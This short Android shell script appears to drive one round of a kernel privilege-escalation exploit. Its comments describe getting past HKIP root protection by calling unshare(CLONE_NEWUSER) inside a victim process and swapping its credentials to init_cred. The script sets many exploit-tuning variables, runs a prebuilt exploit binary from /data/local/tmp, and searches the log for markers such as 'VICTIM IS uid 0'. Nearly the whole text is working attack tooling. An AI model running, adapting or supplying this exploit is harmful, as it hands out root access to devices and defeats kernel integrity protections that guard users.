#!/system/bin/sh
# Round 92: light the HKIP uid_root bit legitimately with unshare(CLONE_NEWUSER)
# inside the victim, then swap task->cred to init_cred.  hkip_check_xid_root() is
# `uid ?: gid`, so a satisfied uid check means the gid check never runs and pid 0
# is not needed.
BIN=/data/local/tmp/glkMF
LOG=/data/local/tmp/l5_r92.log
export GLK_L5=1
export GLK_HKIP_UNSHARE=1
export GLK_L5_VERIFY=1
export GLK_L5_ATTEMPTS=3
export GLK_SIGKICK=1
export GLK_SHIFT=4
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 600 $BIN --load-prebuilt-profile ./profile.bin > $LOG 2>&1
sync
echo "=== round92 verdicts ==="
grep -a "L5 unshare:" $LOG
grep -a "child uid" $LOG
grep -a "VICTIM IS uid 0" $LOG
grep -a "zero window index" $LOG | tail -3
